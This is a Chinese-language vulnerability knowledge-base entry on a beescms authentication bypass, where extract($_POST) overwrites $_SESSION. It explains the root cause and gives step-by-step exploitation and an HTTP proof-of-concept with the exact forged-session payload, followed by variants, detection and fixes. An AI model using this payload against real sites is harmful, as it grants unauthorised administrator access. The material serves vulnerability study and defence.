---
id: web-generic-auth-beescms-extract-post-session-overwrite
title: beescms includes/init.php extract($_POST) 覆盖 $_SESSION：POST 伪造 login_in/admin/login_time 绕过后台登录
type: scenario
domain: web
path: web/generic/auth
technique: php-extract-request-session-overwrite-auth-bypass
aliases:
- extract 覆盖 SESSION
- _SESSION[login_in]=1
- 变量覆盖后台登录绕过
- beescms 登录绕过
- 前台 POST 伪造管理员会话
tags:
- php
- auth-bypass
- variable-overwrite
- extract
- session
- cookie
- cms
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:53:58+08:00'
  notes: 已对照原文与图17-24核对：init.php 在 session_start 后 addsl/fl_value 再 @extract(POST/GET/COOKIE)，is_login 仅校验 login_in/admin/login_time，POST _SESSION[login_in]=1&_SESSION[admin]=1&_SESSION[login_time]=8888888888888 后直接进入后台与图20-22一致；未复跑，extract 覆盖超全局后写回会话未实测。
---

## 一句话结论

beescms 的 `includes/init.php` 在 `session_start()` 之后直接 `@extract($_POST)`/`@extract($_GET)`/`@extract($_COOKIE)`，用户提交名为 `_SESSION` 的数组参数即可把当前作用域的 `$_SESSION` 超全局变量整体替换成攻击者构造的数组；只要往任意引入该文件的页面 POST `_SESSION[login_in]=1&_SESSION[admin]=1&_SESSION[login_time]=<超大值>`，会话在请求结束时被写回，随后访问 `/admin/admin.php` 即被 `is_login()` 判定为已登录，无需任何账号。

## 原理

- `includes/init.php` 是全局引导文件：`session_start()` 建立会话后，对 `$_REQUEST`/`$_COOKIE`/`$_POST`/`$_GET` 做 `addsl()`（`addslashes`）与部分 `fl_value()` 过滤，随后执行 `@extract($_POST); @extract($_GET); @extract($_COOKIE);`。
- `extract()` 把数组的键当成变量名导入当前符号表，默认 flags 为 `EXTR_OVERWRITE`：同名变量已存在时会被直接覆盖。`$_SESSION` 属于符号表中的超全局变量，`extract()` 只保护 `$this` 与 `$GLOBALS`，因此 POST 键 `_SESSION` 会把 `$_SESSION` 替换成请求里的数组。
- 后台鉴权 `is_login()` 只检查 `$_SESSION['login_in']==1 && $_SESSION['admin']`：`if($_SESSION['login_in']==1&&$_SESSION['admin']){ if(time()-$_SESSION['login_time']>3600){ login_out(); } else { $_SESSION['login_time']=time(); ... } return 1; }`。
- 覆盖发生在 `session_start()` 之后：当前请求结束时 PHP 会把（已被替换的）`$_SESSION` 数组写回会话存储，所以伪造数据会持久化到 `PHPSESSID` 对应的服务端会话，下一次请求 `/admin/admin.php` 仍能通过 `is_login()`。
- `login_time` 必须设成远大于当前时间的值（如 `8888888888888`）：否则 `time()-login_time` 可能大于 3600，`is_login()` 会走 `login_out()` 清空会话，表现为「登录后又退出」。
- 过滤不影响该 payload：`fl_value()` 只针对 `select`、`union`、`=`、`%`、`/*` 等 SQL 关键字/符号，POST 分支也只过 `addsl()`；`_SESSION`、`login_in`、`admin`、`login_time` 与超长数字都不含被过滤字符，`[`/`]` 在参数名中用于构造数组，不需要引号。

## 触发条件

- 目标为引入 `includes/init.php` 的 beescms 部署，且该文件保留了 `extract($_POST)`/`extract($_GET)`/`extract($_COOKIE)` 之一（默认模板常见于首页与后台入口）。
- 会话基于 Cookie 的 `PHPSESSID`，服务端会话文件可写（默认 PHP session 配置即可）。
- `is_login()` 仅以 `login_in`、`admin`、`login_time` 三个会话键判定，没有额外的会话签名、IP/UA 绑定或服务端令牌校验。

## 利用步骤

1. 访问首页或任意引入 `init.php` 的页面，拿到 `PHPSESSID`。
2. 在同一个 Cookie 下向该页面 POST：
   `_SESSION[login_in]=1&_SESSION[admin]=1&_SESSION[login_time]=8888888888888`
   `login_time` 取一个远大于 `time()` 的整数。
3. 不要在该请求里附带单引号或点号形式的键（`SESSION['login_in']` 这类写法不会被解析为数组键），参数名必须写成 `_SESSION[login_in]`。
4. 请求返回后，服务端会话已被写回；直接访问 `/admin/admin.php`，页面应直接显示后台，不再跳转 `login.php`。
5. 之后可继续使用同一会话访问上传、模板、栏目等后台功能。

## PoC

```http
POST /index.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<任意有效会话>
Content-Type: application/x-www-form-urlencoded

_SESSION[login_in]=1&_SESSION[admin]=1&_SESSION[login_time]=8888888888888
```

```http
GET /admin/admin.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<同一会话>
```

```text
# 响应中不再出现跳到 login.php 的重定向，直接渲染后台首页
```

## 变体与关联

- 变体：`extract($_GET)` 同样可用，GET 版会先经 `fl_value()`，但键名与数值不受影响；`extract($_COOKIE)` 可把伪造数据放进 Cookie 参数。
- 变体：若 `is_login()` 还校验 `admin_purview`、`admin_id` 等键，按代码补全对应 `_SESSION[...]` 键值即可。
- 变体：如果 `login_time` 检查是 `time()-login_time > 3600` 之外的写法（例如只判断非空），可直接给 `login_time=1`；若反过来要求过期时间，则填当前时间附近的合法值。
- 关联：[[web-generic-auth-php-variable-variable-config-array-bypass]] 是 `$$key` 变量变量覆盖鉴权配置的同类思路；`extract` 覆盖 `$_SESSION` 是直接伪造身份而非绕过某个配置判断。
- 边界：`extract()` 改为 `EXTR_SKIP`、显式使用 `$_SESSION` 前重新从 session 读取、或在 `session_start()` 之前完成请求变量导入且之后重建会话，都会使覆盖失效。

## 检测与防御

- 检测：请求体/查询串出现 `_SESSION[`、`login_in`、`admin`、超长 `login_time` 等参数；同一会话先访问前台再直接命中后台页面；后台页面无登录日志却出现操作记录。
- 修复：禁止对 `$_POST`/`$_GET`/`$_COOKIE`/`$_REQUEST` 使用 `extract()`；如需解包，显式白名单键名并检查类型。
- 加固：`session_start()` 后不要接受任何来自请求的同名变量；登录态加入服务端签名的令牌或 `session_regenerate_id()`；对后台会话校验登录时间、IP/UA 与权限来源。
